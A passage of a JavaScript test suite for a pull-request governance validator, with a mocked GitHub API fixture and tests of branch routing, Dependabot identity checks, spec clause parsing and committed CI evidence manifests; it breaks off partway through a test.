import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import test from 'node:test';

import {
  CANONICAL_REPOSITORY,
  CANONICAL_REPOSITORY_ID,
  CONTRACT_PATH,
  DEPENDABOT,
  GITHUB_WEB_FLOW,
  GOVERNANCE_ACTOR,
  parseSpecification,
  sha256,
  validatePullRequestContract,
  validatePullRequestContractLive,
  workflowUsesOnlyDifference,
} from './check-pr-spec-contract.mjs';

const BASE_SHA = 'a'.repeat(40);
const RED_SHA = 'b'.repeat(40);
const GREEN_SHA = 'c'.repeat(40);
const HEAD_SHA = 'd'.repeat(40);
const MAIN_SHA = 'e'.repeat(40);
const RED_TREE_SHA = '1'.repeat(40);
const GREEN_TREE_SHA = '2'.repeat(40);
const HEAD_TREE_SHA = '3'.repeat(40);
const BASE_TREE_SHA = '3b'.repeat(20);
const WORKFLOW_BLOB = '4'.repeat(40);
const SCRIPT_BLOB = '5'.repeat(40);
const TEST_BLOB = '6'.repeat(40);
const LOCK_BLOB = '7'.repeat(40);
const DOC_BLOB = '8'.repeat(40);
const ADR_BLOB = '8a'.repeat(20);
const SIGNAL_BLOB = '8b'.repeat(20);
const BEFORE_BLOB = '9'.repeat(40);
const AFTER_BLOB = '0'.repeat(40);
const SPEC_BLOB = 'f'.repeat(40);
const CONTRACT_BLOB = '1a'.repeat(20);
const VALIDATOR_BLOB = '2a'.repeat(20);
const TARGET_WORKFLOW_BLOB = '3a'.repeat(20);
const WORKFLOW_ID = 777;
const SOURCE_COMMAND = 'semgrep --version\nbash scripts/ci-local-gates.sh\n';
const SOURCE_WORKFLOW = `name: Code Quality\non:\n  pull_request:\njobs:\n  local-gates-mirror:\n    name: Local gates (mirror of scripts/ci-local-gates.sh)\n    runs-on: ubuntu-latest\n    steps:\n      - name: Run the gate script\n        run: |\n          semgrep --version\n          bash scripts/ci-local-gates.sh\n`;
const TRUST_VALIDATOR = "export const DEPENDABOT = Object.freeze({ login: 'dependabot[bot]' });\n";
const TRUST_TARGET_WORKFLOW = 'name: PR\n# Validate canonical PR metadata and machine receipt\n';
const BEFORE_BYTES = Buffer.from('broken implementation\n');
const AFTER_BYTES = Buffer.from('correct implementation\n');
const PROOF_TEST_PATH = 'backend/src/value.spec.ts';
const PROOF_TEST_NAME = 'rejects the broken implementation and accepts the correction';
const DEFAULT_FAILURE = 'a change is promoted without its required machine evidence';

function canonical(value) {
  if (Array.isArray(value)) return `[${value.map(canonical).join(',')}]`;
  if (value !== null && typeof value === 'object') {
    return `{${Object.keys(value).sort().map((key) => `${JSON.stringify(key)}:${canonical(value[key])}`).join(',')}}`;
  }
  return JSON.stringify(value);
}

function clause(id, overrides = {}) {
  const fields = {
    applies: 'all implementation and verification changes',
    normative: 'The implementation MUST satisfy the approved behavior and MUST fail closed.',
    falsified: 'a change is promoted without its required machine evidence',
    why: 'A prior review found that prose alone could authorize incorrect behavior.',
    enforced: '`scripts/check-pr-spec-contract.mjs` and its hostile mutation suite',
    ...overrides,
  };
  return `### ${id} — governed behavior\n\n**Applies to:** ${fields.applies}\n\n**Normative:** ${fields.normative}\n\n**Falsified by:** ${fields.falsified}\n\n**Why:** ${fields.why}\n\n**Enforced by:** ${fields.enforced}\n`;
}

const BASE_SPEC = `${clause('INV-VERIFY-050')}\n${clause('INV-SEC-020')}`;

function repo() {
  return { id: CANONICAL_REPOSITORY_ID, full_name: CANONICAL_REPOSITORY };
}

function event(head = 'feature/example', base = 'dev', author = { login: 'maintainer', id: 7, type: 'User' }) {
  return {
    action: 'synchronize',
    repository: repo(),
    sender: author,
    pull_request: {
      number: 42,
      state: 'open',
      draft: false,
      updated_at: '2026-09-04T12:00:00Z',
      body: 'Body is descriptive only; the committed manifest authorizes.',
      user: author,
      base: { ref: base, sha: BASE_SHA, repo: repo() },
      head: { ref: head, sha: HEAD_SHA, repo: repo() },
    },
  };
}

function dependabotEvent(head = 'dependabot/npm_and_yarn/typescript-6', base = 'dev') {
  return event(head, base, { ...DEPENDABOT, type: 'Bot' });
}

function protectedPromotionEvent(head = 'dev', base = 'main') {
  const value = event(head, base, { ...GOVERNANCE_ACTOR, type: 'User' });
  if (base === 'main') value.pull_request.base.sha = MAIN_SHA;
  if (head === 'main') value.pull_request.head.sha = MAIN_SHA;
  return value;
}

function fileEntry(filePath, blob) {
  return { path: filePath, mode: '100644', type: 'blob', sha: blob };
}

function inputEntries() {
  return [
    fileEntry('.github/workflows/code-quality-gates.yml', WORKFLOW_BLOB),
    fileEntry('scripts/ci-local-gates.sh', SCRIPT_BLOB),
    fileEntry('backend/src/value.spec.ts', TEST_BLOB),
    fileEntry('pnpm-lock.yaml', LOCK_BLOB),
    fileEntry('docs/architecture/MASTERPIECE_WORKFLOW.md', DOC_BLOB),
    fileEntry('docs/architecture/ADR/ADR-001-MULTI-SURFACE-DELIVERY.md', ADR_BLOB),
    fileEntry('docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md', SPEC_BLOB),
    fileEntry('docs/MONITORING_OBSERVABILITY_SETUP.md', SIGNAL_BLOB),
  ];
}

function baseEntries() {
  return [
    ...inputEntries().filter((entry) => entry.path !== PROOF_TEST_PATH),
    fileEntry('backend/src/value.ts', BEFORE_BLOB),
  ];
}

function closure(entries = inputEntries()) {
  const sorted = [...entries].sort((left, right) => left.path === right.path ? 0 : left.path < right.path ? -1 : 1);
  return {
    count: sorted.length,
    digest: sha256(sorted.map((entry) => `${entry.path}\0${entry.mode}\0${entry.type}\0${entry.sha}\n`).join('')),
  };
}

function mutationFile() {
  return {
    path: 'backend/src/value.ts',
    status: 'modified',
    before_git_sha: BEFORE_BLOB,
    before_sha256: sha256(BEFORE_BYTES),
    after_git_sha: AFTER_BLOB,
    after_sha256: sha256(AFTER_BYTES),
  };
}

function lifecycleEntry(requirement = 'INV-VERIFY-050', observableFailure = DEFAULT_FAILURE) {
  return {
    requirement,
    acceptance_criterion: {
      reference: `docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md#${requirement}/Falsified-by`,
      observable_failure: observableFailure,
    },
    architecture_decision: {
      status: 'applicable',
      reference: 'docs/architecture/ADR/ADR-001-MULTI-SURFACE-DELIVERY.md#decision',
      reason: null,
      approver: null,
    },
    implementation_task_and_changed_boundary: {
      task_reference: 'PR#42',
      changed_paths: ['backend/src/value.ts'],
    },
    independent_test_or_review_evidence: {
      binding: 'manifest.source+proof+mutation+red+green',
      test_path: PROOF_TEST_PATH,
      test_name: PROOF_TEST_NAME,
    },
    production_signal_and_threshold: {
      status: 'applicable',
      reference: 'docs/MONITORING_OBSERVABILITY_SETUP.md#backend-error-rate',
      threshold: 'backend error rate <= 1% for 30 minutes',
      reason: null,
      approver: null,
    },
    rollback_containment_or_forward_recovery: {
      mode: 'rollback',
      control: 'Revert the authenticated mutation and rerun the canonical verification battery.',
      reference: 'docs/architecture/MASTERPIECE_WORKFLOW.md#completion-states',
    },
  };
}

function governedNotApplicable(reason) {
  return {
    status: 'N/A',
    reference: null,
    reason,
    approver: {
      login: 'MILTONADINA',
      id: 106546372,
      approval_reference: 'https://github.com/MILTONADINA/BrightPath/pull/42#issuecomment-123456',
    },
  };
}

function governedSignalNotApplicable(reason) {
  return { ...governedNotApplicable(reason), threshold: null };
}

function installApprovalComment(state, field, overrides = {}) {
  const entry = state.receipt.lifecycle[0];
  const approver = entry[field].approver;
  state.comments[123456] = {
    id: 123456,
    html_url: approver.approval_reference,
    issue_url: 'https://api.github.com/repos/MILTONADINA/BrightPath/issues/42',
    body: `BRIGHTPATH-LIFECYCLE-N-A/v1 manifest_blob=${CONTRACT_BLOB} pr=42 clause=${entry.requirement} link=${field}`,
    user: { login: approver.login, id: approver.id },
    author_association: 'OWNER',
    created_at: '2026-09-04T12:00:00Z',
    updated_at: '2026-09-04T12:00:00Z',
    ...overrides,
  };
}

function makeReceipt() {
  const inputs = closure();
  const files = [mutationFile()];
  const lifecycle = [lifecycleEntry()];
  const receipt = {
    schema: 'brightpath-conformance/v3',
    clauses: ['INV-VERIFY-050'],
    change_summary: 'Enforce the complete immutable machine-evidence contract without changing unrelated behavior.',
    lifecycle,
    source: {
      repository: CANONICAL_REPOSITORY,
      repository_id: CANONICAL_REPOSITORY_ID,
      workflow_id: WORKFLOW_ID,
      workflow_path: '.github/workflows/code-quality-gates.yml',
      workflow_blob_sha: WORKFLOW_BLOB,
      job_id: 'local-gates-mirror',
      job_name: 'Local gates (mirror of scripts/ci-local-gates.sh)',
      step_name: 'Run the gate script',
      command_sha256: sha256(SOURCE_COMMAND),
      input_closure_sha256: inputs.digest,
      input_count: inputs.count,
    },
    proof: {
      test_path: PROOF_TEST_PATH,
      test_name: PROOF_TEST_NAME,
      test_blob_sha: TEST_BLOB,
      expected_failure_sha256: '',
    },
    mutation: {
      red_tree_sha: RED_TREE_SHA,
      green_tree_sha: GREEN_TREE_SHA,
      files,
      digest: sha256(canonical(files)),
    },
    red: {
      run_id: 101,
      job_id: 201,
      check_suite_id: 301,
      head_sha: RED_SHA,
      base_sha: BASE_SHA,
      conclusion: 'failure',
    },
    green: {
      run_id: 102,
      job_id: 202,
      check_suite_id: 302,
      head_sha: GREEN_SHA,
      base_sha: BASE_SHA,
      conclusion: 'success',
    },
  };
  receipt.proof.expected_failure_sha256 = expectedFailureDigest(receipt);
  return receipt;
}

function expectedFailureDigest(receipt) {
  return sha256(canonical(receipt.lifecycle.map((entry) => ({
    requirement: entry.requirement,
    reference: entry.acceptance_criterion.reference,
    observable_failure: entry.acceptance_criterion.observable_failure,
  })).sort((left, right) => left.requirement.localeCompare(right.requirement))));
}

function association(pr, headSha, baseSha = BASE_SHA) {
  return {
    number: pr.number,
    base: { ref: pr.base.ref, sha: baseSha, repo: { id: CANONICAL_REPOSITORY_ID } },
    head: { ref: pr.head.ref, sha: headSha, repo: { id: CANONICAL_REPOSITORY_ID } },
  };
}

function fingerprint(label, receipt) {
  return [
    'BRIGHTPATH-CONFORMANCE/v3',
    label.toUpperCase(),
    `clauses=${[...receipt.clauses].sort().join(',')}`,
    `test=${receipt.proof.test_path}#${receipt.proof.test_name}`,
    `test_blob=${receipt.proof.test_blob_sha}`,
    `expected_failure=${receipt.proof.expected_failure_sha256}`,
    `mutation=${receipt.mutation.digest}`,
    `command=${receipt.source.command_sha256}`,
    `closure=${receipt.source.input_closure_sha256}`,
  ].join(' ');
}

function graphProofExecutionLine(label, receipt) {
  return [
    'BRIGHTPATH-GRAPH-PROOF/v1',
    `path=${receipt.proof.test_path}`,
    `test=${receipt.proof.test_name}`,
    `blob=${receipt.proof.test_blob_sha}`,
    `base=${receipt[label].base_sha}`,
    `head=${receipt[label].head_sha}`,
    `result=${label === 'red' ? 'FAIL' : 'PASS'}`,
  ].join(' ');
}

function evidenceLog(label, receipt) {
  const graphLine = receipt.proof.test_path.startsWith('scripts/masterpiece/')
    ? `${graphProofExecutionLine(label, receipt)}\n` : '';
  return `${fingerprint(label, receipt)}\n${graphLine}`;
}

function proofSource(receipt) {
  const marker = receipt.proof.test_path.startsWith('scripts/masterpiece/')
    ? `# BRIGHTPATH-GRAPH-PROOF-TEST: ${receipt.proof.test_name}\n` : '';
  return Buffer.from(`${marker}${receipt.proof.test_name}\n${fingerprint('red', receipt)}\n${fingerprint('green', receipt)}\n`);
}

function encodedFile(text, blobSha) {
  return { type: 'file', encoding: 'base64', size: Buffer.byteLength(text), sha: blobSha, content: Buffer.from(text).toString('base64') };
}

function makeFixture(pullEvent = event()) {
  pullEvent = structuredClone(pullEvent);
  const receipt = makeReceipt();
  const redFiles = [...inputEntries(), fileEntry('backend/src/value.ts', BEFORE_BLOB)];
  const greenFiles = [...inputEntries(), fileEntry('backend/src/value.ts', AFTER_BLOB)];
  const state = {
    pullEvent,
    pullReads: 0,
    mainReads: 0,
    finalPull: null,
    finalMainSha: MAIN_SHA,
    branchHeads: {
      main: MAIN_SHA,
      dev: pullEvent.pull_request.head.ref === 'dev'
        ? pullEvent.pull_request.head.sha
        : pullEvent.pull_request.base.sha,
    },
    finalComment: null,
    commentReads: 0,
    receipt,
    baseSpec: BASE_SPEC,
    headSpec: BASE_SPEC,
    files: [
      { filename: 'backend/src/value.spec.ts' },
      { filename: 'backend/src/value.ts' },
      { filename: CONTRACT_PATH },
    ],
    comparisons: {
      [`${BASE_SHA}...${HEAD_SHA}`]: { status: 'ahead', ahead_by: 3, behind_by: 0 },
      [`${pullEvent.pull_request.base.sha}...${pullEvent.pull_request.head.sha}`]: { status: 'ahead', ahead_by: 3, behind_by: 0 },
      [`${BASE_SHA}...${RED_SHA}`]: { status: 'ahead', ahead_by: 1, behind_by: 0 },
      [`${RED_SHA}...${GREEN_SHA}`]: { status: 'ahead', ahead_by: 1, behind_by: 0 },
    },
    trees: {
      [BASE_SHA]: { sha: BASE_TREE_SHA, truncated: false, tree: baseEntries() },
      [RED_SHA]: { sha: RED_TREE_SHA, truncated: false, tree: redFiles },
      [GREEN_SHA]: { sha: GREEN_TREE_SHA, truncated: false, tree: greenFiles },
      [HEAD_SHA]: { sha: HEAD_TREE_SHA, truncated: false, tree: [...greenFiles, fileEntry(CONTRACT_PATH, CONTRACT_BLOB)] },
    },
    blobs: {
      [BEFORE_BLOB]: BEFORE_BYTES,
      [AFTER_BLOB]: AFTER_BYTES,
      [ADR_BLOB]: Buffer.from('# Architecture decision\n\n## Decision\n\nKeep the boundary.\n'),
      [SIGNAL_BLOB]: Buffer.from('# Monitoring\n\n## Backend error rate\n\nObserve errors.\n'),
      [DOC_BLOB]: Buffer.from('# Workflow\n\n## Completion states\n\nTrack completion.\n'),
      [TEST_BLOB]: proofSource(receipt),
    },
    headCommit: { sha: HEAD_SHA, parents: [{ sha: GREEN_SHA }] },
    runs: {},
    suites: {},
    jobs: {},
    logs: {},
    workflowRunIds: [],
    workflow: { id: WORKFLOW_ID, path: '.github/workflows/code-quality-gates.yml', state: 'active' },
    contents: new Map(),
    commits: [],
    graphqlCommits: {},
    comments: {},
    errors: {},
  };

  for (const [label, runId, jobId, suiteId, headSha, conclusion] of [
    ['red', 101, 201, 301, RED_SHA, 'failure'],
    ['green', 102, 202, 302, GREEN_SHA, 'success'],
  ]) {
    const prs = [association(pullEvent.pull_request, headSha)];
    state.runs[runId] = {
      id: runId,
      workflow_id: WORKFLOW_ID,
      repository: repo(),
      head_repository: repo(),
      head_sha: headSha,
      path: '.github/workflows/code-quality-gates.yml',
      event: 'pull_request',
      status: 'completed',
      conclusion,
      check_suite_id: suiteId,
      pull_requests: structuredClone(prs),
    };
    state.suites[suiteId] = {
      id: suiteId,
      head_sha: headSha,
      app: { id: 15368, slug: 'github-actions' },
      status: 'completed',
      conclusion,
      pull_requests: structuredClone(prs),
    };
    state.jobs[runId] = [{
      id: jobId,
      run_id: runId,
      check_run_url: `https://api.github.test/check-runs/${jobId}`,
      name: 'Local gates (mirror of scripts/ci-local-gates.sh)',
      head_sha: headSha,
      status: 'completed',
      conclusion,
      steps: [{ name: 'Run the gate script', status: 'completed', conclusion }],
    }];
    state.logs[jobId] = evidenceLog(label, receipt);
  }

  function sync() {
    state.contents.set(`${HEAD_SHA}:${CONTRACT_PATH}`, encodedFile(JSON.stringify(state.receipt), CONTRACT_BLOB));
    state.contents.set(`${HEAD_SHA}:docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md`, encodedFile(state.headSpec, SPEC_BLOB));
    state.contents.set(`${BASE_SHA}:docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md`, encodedFile(state.baseSpec, SPEC_BLOB));
    state.contents.set(`${MAIN_SHA}:docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md`, encodedFile(BASE_SPEC, SPEC_BLOB));
    state.contents.set(`${MAIN_SHA}:.github/workflows/code-quality-gates.yml`, encodedFile(SOURCE_WORKFLOW, WORKFLOW_BLOB));
    state.contents.set(`${MAIN_SHA}:scripts/check-pr-spec-contract.mjs`, encodedFile(TRUST_VALIDATOR, VALIDATOR_BLOB));
    state.contents.set(`${MAIN_SHA}:.github/workflows/pr-spec-contract.yml`, encodedFile(TRUST_TARGET_WORKFLOW, TARGET_WORKFLOW_BLOB));
    state.logs[201] = evidenceLog('red', state.receipt);
    state.logs[202] = evidenceLog('green', state.receipt);
  }
  sync();

  const api = {
    async request(route, parameters) {
      if (state.errors[route]) throw new Error(state.errors[route]);
      if (route === 'GET /repos/{owner}/{repo}') return { data: { ...repo(), default_branch: 'main' } };
      if (route.endsWith('/branches/{branch}')) {
        if (parameters.branch === 'dev') {
          return { data: { name: 'dev', commit: { sha: state.branchHeads.dev } } };
        }
        state.mainReads += 1;
        return { data: { name: 'main', commit: { sha: state.mainReads > 1 ? state.finalMainSha : MAIN_SHA } } };
      }
      if (route.endsWith('/pulls/{pull_number}')) {
        state.pullReads += 1;
        return { data: structuredClone(state.pullReads > 1 && state.finalPull ? state.finalPull : state.pullEvent.pull_request) };
      }
      if (route.includes('/compare/')) return { data: state.comparisons[parameters.basehead] };
      if (route.endsWith('/contents/{path}')) {
        const value = state.contents.get(`${parameters.ref}:${parameters.path}`);
        if (!value) throw new Error(`missing content ${parameters.ref}:${parameters.path}`);
        return { data: structuredClone(value) };
      }
      if (route.endsWith('/commits/{ref}')) return { data: structuredClone(state.headCommit) };
      if (route.endsWith('/git/trees/{tree_sha}')) return { data: structuredClone(state.trees[parameters.tree_sha]) };
      if (route.endsWith('/git/blobs/{file_sha}')) {
        const bytes = state.blobs[parameters.file_sha];
        if (!bytes) throw new Error(`missing blob ${parameters.file_sha}`);
        return { data: { sha: parameters.file_sha, encoding: 'base64', size: bytes.length, content: bytes.toString('base64') } };
      }
      if (route.endsWith('/actions/workflows/{workflow_id}')) return { data: structuredClone(state.workflow) };
      if (route.endsWith('/actions/workflows/{workflow_id}/runs')) {
        const values = state.workflowRunIds.map((id) => structuredClone(state.runs[id]));
        return { data: { total_count: values.length, workflow_runs: values } };
      }
      if (route.endsWith('/actions/runs/{run_id}')) return { data: structuredClone(state.runs[parameters.run_id]) };
      if (route.endsWith('/check-suites/{check_suite_id}')) return { data: structuredClone(state.suites[parameters.check_suite_id]) };
      if (route.endsWith('/issues/comments/{comment_id}')) {
        state.commentReads += 1;
        const value = state.commentReads > 1 && state.finalComment
          ? state.finalComment
          : state.comments[parameters.comment_id];
        if (!value) throw new Error(`missing comment ${parameters.comment_id}`);
        return { data: structuredClone(value) };
      }
      throw new Error(`unexpected request ${route}`);
    },
    async paginate(route, parameters) {
      if (state.errors[route]) throw new Error(state.errors[route]);
      if (route.endsWith('/files')) return structuredClone(state.files);
      if (route.endsWith('/commits')) return structuredClone(state.commits);
      if (route.endsWith('/actions/runs/{run_id}/jobs')) return structuredClone(state.jobs[parameters.run_id]);
      throw new Error(`unexpected pagination ${route}`);
    },
    async requestText(route, parameters) {
      if (state.errors[route]) throw new Error(state.errors[route]);
      if (route.endsWith('/actions/jobs/{job_id}/logs')) return state.logs[parameters.job_id];
      throw new Error(`unexpected text request ${route}`);
    },
    async graphql(_query, variables) {
      if (state.errors.graphql) throw new Error(state.errors.graphql);
      return { repository: { object: structuredClone(state.graphqlCommits[variables.oid]) } };
    },
  };
  return { state, api, sync };
}

async function humanErrors(mutate = () => {}, customEvent = event(), afterSync = () => {}) {
  const fixture = makeFixture(customEvent);
  const beforeReceipt = JSON.stringify(fixture.state.receipt);
  const beforeSpec = fixture.state.headSpec;
  const beforeBaseSpec = fixture.state.baseSpec;
  mutate(fixture.state, fixture);
  const originalExpectedFailure = JSON.parse(beforeReceipt)?.proof?.expected_failure_sha256;
  if (typeof fixture.state.receipt === 'object' &&
      fixture.state.receipt?.proof?.expected_failure_sha256 === originalExpectedFailure) {
    fixture.state.receipt.proof.expected_failure_sha256 = expectedFailureDigest(fixture.state.receipt);
  }
  if (JSON.stringify(fixture.state.receipt) !== beforeReceipt) {
    const receiptText = typeof fixture.state.receipt === 'string'
      ? fixture.state.receipt
      : JSON.stringify(fixture.state.receipt);
    fixture.state.contents.set(
      `${HEAD_SHA}:${CONTRACT_PATH}`,
      encodedFile(receiptText, CONTRACT_BLOB),
    );
    if (typeof fixture.state.receipt === 'object') {
      fixture.state.logs[201] = evidenceLog('red', fixture.state.receipt);
      fixture.state.logs[202] = evidenceLog('green', fixture.state.receipt);
      fixture.state.blobs[TEST_BLOB] = proofSource(fixture.state.receipt);
    }
  }
  if (fixture.state.headSpec !== beforeSpec) {
    fixture.state.contents.set(
      `${HEAD_SHA}:docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md`,
      encodedFile(fixture.state.headSpec, SPEC_BLOB),
    );
  }
  if (fixture.state.baseSpec !== beforeBaseSpec) {
    fixture.state.contents.set(
      `${BASE_SHA}:docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md`,
      encodedFile(fixture.state.baseSpec, SPEC_BLOB),
    );
  }
  afterSync(fixture.state, fixture);
  return validatePullRequestContractLive(customEvent, BASE_SPEC, fixture.api, MAIN_SHA);
}

function configureDependabot(fixture, workflow = false) {
  const { state } = fixture;
  state.files = workflow ? [{ filename: '.github/workflows/example.yml' }] : [
    { filename: 'package.json' },
    { filename: 'pnpm-lock.yaml' },
  ];
  state.commits = [{
    sha: HEAD_SHA,
    author: { ...DEPENDABOT, type: 'Bot' },
    committer: { ...GITHUB_WEB_FLOW, type: 'User' },
    commit: {
      author: { name: DEPENDABOT.login, email: `${DEPENDABOT.id}+dependabot[bot]@users.noreply.github.com` },
      committer: { name: 'GitHub', email: 'noreply@github.com' },
      verification: { verified: true },
    },
  }];
  state.graphqlCommits[HEAD_SHA] = {
    oid: HEAD_SHA,
    author: {
      name: DEPENDABOT.login,
      email: `${DEPENDABOT.id}+dependabot[bot]@users.noreply.github.com`,
      user: { login: DEPENDABOT.login, databaseId: DEPENDABOT.id },
    },
    signature: {
      isValid: true,
      wasSignedByGitHub: true,
      signer: { login: GITHUB_WEB_FLOW.login, databaseId: GITHUB_WEB_FLOW.id },
    },
  };
  const prs = [association(state.pullEvent.pull_request, HEAD_SHA)];
  state.runs[103] = {
    id: 103,
    workflow_id: WORKFLOW_ID,
    repository: repo(),
    head_repository: repo(),
    head_sha: HEAD_SHA,
    path: '.github/workflows/code-quality-gates.yml',
    event: 'pull_request',
    status: 'completed',
    conclusion: 'success',
    check_suite_id: 303,
    pull_requests: structuredClone(prs),
  };
  state.suites[303] = {
    id: 303,
    head_sha: HEAD_SHA,
    app: { id: 15368, slug: 'github-actions' },
    status: 'completed',
    conclusion: 'success',
    pull_requests: structuredClone(prs),
  };
  state.jobs[103] = [{
    id: 203,
    run_id: 103,
    check_run_url: 'https://api.github.test/check-runs/203',
    name: 'Local gates (mirror of scripts/ci-local-gates.sh)',
    head_sha: HEAD_SHA,
    status: 'completed',
    conclusion: 'success',
    steps: [{ name: 'Run the gate script', status: 'completed', conclusion: 'success' }],
  }];
  state.workflowRunIds = [103];
  if (workflow) {
    const before = `name: CI\non: [pull_request]\npermissions: {contents: read}\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa # v4\n      - run: npm test\n`;
    const after = before.replace('a'.repeat(40) + ' # v4', 'b'.repeat(40) + ' # v5');
    state.contents.set(`${BASE_SHA}:.github/workflows/example.yml`, encodedFile(before, '4b'.repeat(20)));
    state.contents.set(`${HEAD_SHA}:.github/workflows/example.yml`, encodedFile(after, '5b'.repeat(20)));
  }
}

async function dependabotErrors(mutate = () => {}, workflow = false) {
  const prEvent = dependabotEvent(workflow ? 'dependabot/github_actions/checkout-5' : undefined);
  const fixture = makeFixture(prEvent);
  configureDependabot(fixture, workflow);
  mutate(fixture.state, fixture);
  fixture.sync();
  return validatePullRequestContractLive(prEvent, BASE_SPEC, fixture.api, MAIN_SHA);
}

for (const branch of ['feature/attendance', 'feature/urgent-auth-fix', 'dependabot/npm_and_yarn/react-19']) {
  test(`human route ${branch} may target dev`, () => assert.deepEqual(validatePullRequestContract(event(branch)).errors, []));
}

// Owner decision 2026-09-29: fix/*, chore/*, release/* and hotfix/* are retired.
test('retired fix/chore/release/hotfix routes cannot target dev', () => {
  for (const branch of ['fix/login', 'chore/ci', 'release/1.2.0', 'hotfix/auth']) {
    assert.match(validatePullRequestContract(event(branch)).errors.join(' '), /must come from feature\/\*, dependabot\/\*, or main/);
  }
});

test('malformed feature names cannot target dev', () => {
  for (const branch of ['feature', 'feature/', 'Feature/x', 'features/x']) {
    assert.match(validatePullRequestContract(event(branch)).errors.join(' '), /must come from feature\/\*, dependabot\/\*, or main/);
  }
});

test('only the dev promotion targets main', () => {
  assert.deepEqual(validatePullRequestContract(protectedPromotionEvent()).errors, []);
  for (const branch of ['hotfix/auth', 'fix/login', 'release/1.2.0', 'feature/urgent-auth-fix']) {
    assert.match(validatePullRequestContract(event(branch, 'main')).errors.join(' '), /Pull requests to main must come from dev\./);
  }
});

test('main reconciliation may target dev only for the pinned actor', () => {
  assert.deepEqual(validatePullRequestContract(protectedPromotionEvent('main', 'dev')).errors, []);
  assert.match(validatePullRequestContract(event('main', 'dev')).errors.join(' '), /pinned governance actor/);
});

test('invalid base/head routes fail closed', () => {
  assert.match(validatePullRequestContract(event('feature/no', 'main')).errors.join(' '), /must come from dev/);
  assert.match(validatePullRequestContract(event('random/no', 'dev')).errors.join(' '), /must come from feature/);
});

test('all body-sensitive action types are explicit and no narrower set is accepted', () => {
  for (const action of ['opened', 'reopened', 'synchronize', 'edited']) {
    const value = event(); value.action = action;
    assert.deepEqual(validatePullRequestContract(value).errors, []);
  }
  const value = event(); value.action = 'closed';
  assert.match(validatePullRequestContract(value).errors.join(' '), /action must be opened/);
});

test('canonical repository name and immutable ID are both required', () => {
  const value = event(); value.repository.id = 1;
  assert.match(validatePullRequestContract(value).errors.join(' '), /repository must be/);
});

test('forks and missing SHAs are rejected', () => {
  const fork = event(); fork.pull_request.head.repo = { id: 9, full_name: 'fork/BrightPath' };
  assert.match(validatePullRequestContract(fork).errors.join(' '), /Fork pull requests/);
  const missing = event(); delete missing.pull_request.head.sha;
  assert.match(validatePullRequestContract(missing).errors.join(' '), /immutable base and head/);
});

test('human branch named dependabot receives no bot exemption', () => {
  const value = event('dependabot/npm_and_yarn/fake');
  assert.equal(validatePullRequestContract(value).dependabot, false);
});

test('wrong Dependabot account ID receives no bot exemption', () => {
  const value = dependabotEvent(); value.pull_request.user.id = 9;
  assert.equal(validatePullRequestContract(value).dependabot, false);
});

test('spec parser requires the five unique structural fields', () => {
  assert.deepEqual(parseSpecification(BASE_SPEC).errors, []);
  assert.match(parseSpecification('### INV-X-001 — heading only\n').errors.join(' '), /Applies to.*found 0/);
  assert.match(parseSpecification(clause('INV-X-001') + clause('INV-X-001')).errors.join(' '), /more than once/);
});

test('valid human machine contract authenticates end to end with main != dev', async () => {
  assert.notEqual(MAIN_SHA, BASE_SHA);
  assert.deepEqual(await humanErrors(), []);
});

test('PR body edits cannot alter authorization because manifest is head-bound', async () => {
  const value = event();
  const fixture = makeFixture(value);
  fixture.state.pullEvent.pull_request.body = 'edited after event';
  fixture.sync();
  assert.deepEqual(await validatePullRequestContractLive(value, BASE_SPEC, fixture.api, MAIN_SHA), []);
});

test('missing or malformed committed manifest fails closed', async () => {
  assert.match((await humanErrors((state) => state.contents.delete(`${HEAD_SHA}:${CONTRACT_PATH}`))).join(' '), /committed head-bound/);
  assert.match((await humanErrors((state) => state.receipt = '{')).join(' '), /valid JSON|manifest/);
});

test('placeholder change summary fails closed', async () => {
  assert.match((await humanErrors((state) => { state.receipt.change_summary = 'TODO placeholder'; })).join(' '), /change_summary/);
});

test('heading-only new clause cannot authorize a change', async () => {
  const errors = await humanErrors((state) => {
    state.receipt.clauses = ['INV-NEW-999'];
    state.receipt.lifecycle = [lifecycleEntry('INV-NEW-999')];
    state.headSpec += '\n### INV-NEW-999 — heading only\n';
  });
  assert.match(errors.join(' '), /Applies to.*found 0/);
});

test('complete new clause in the committed head can authorize a change', async () => {
  assert.deepEqual(await humanErrors((state) => {
    state.receipt.clauses = ['INV-NEW-999'];
    state.receipt.lifecycle = [lifecycleEntry('INV-NEW-999')];
    state.headSpec += `\n${clause('INV-NEW-999')}`;
  }), []);
});

test('head cannot delete a clause that exists only on the actual dev base', async () => {
  assert.match((await humanErrors((state) => {
    state.baseSpec += `\n${clause('INV-DEV-777')}`;
  })).join(' '), /cannot remove base clause INV-DEV-777/);
});

test('lifecycle entries are unique and exactly equal the declared clause set', async () => {
  assert.match((await humanErrors((state) => { state.receipt.lifecycle = []; })).join(' '), /lifecycle must contain/);
  assert.match((await humanErrors((state) => {
    state.receipt.clauses.push('INV-SEC-020');
  })).join(' '), /exactly equal the declared clause set/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle.push(structuredClone(state.receipt.lifecycle[0]));
  })).join(' '), /unique and exactly equal/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].requirement = 'INV-SEC-020';
  })).join(' '), /exactly equal the declared clause set/);
});

test('lifecycle acceptance criterion binds the exact clause observable failure', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].acceptance_criterion.reference = 'docs/architecture/specs/PLATFORM_INVARIANTS_SPEC.md#INV-SEC-020/Falsified-by';
  })).join(' '), /exact observable failure/);
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].acceptance_criterion.observable_failure = 'a different but still substantive observable outcome';
  })).join(' '), /exact observable failure/);
});

test('lifecycle architecture decision requires a real document or governed N/A', async () => {
  assert.match((await humanErrors((state) => {
    state.receipt.lifecycle[0].architecture_decision.reference = 'docs/architecture/ADR/DOES-NOT-EXIST.md#decision';
  })).join(' '), /missing GREEN-tree document/);
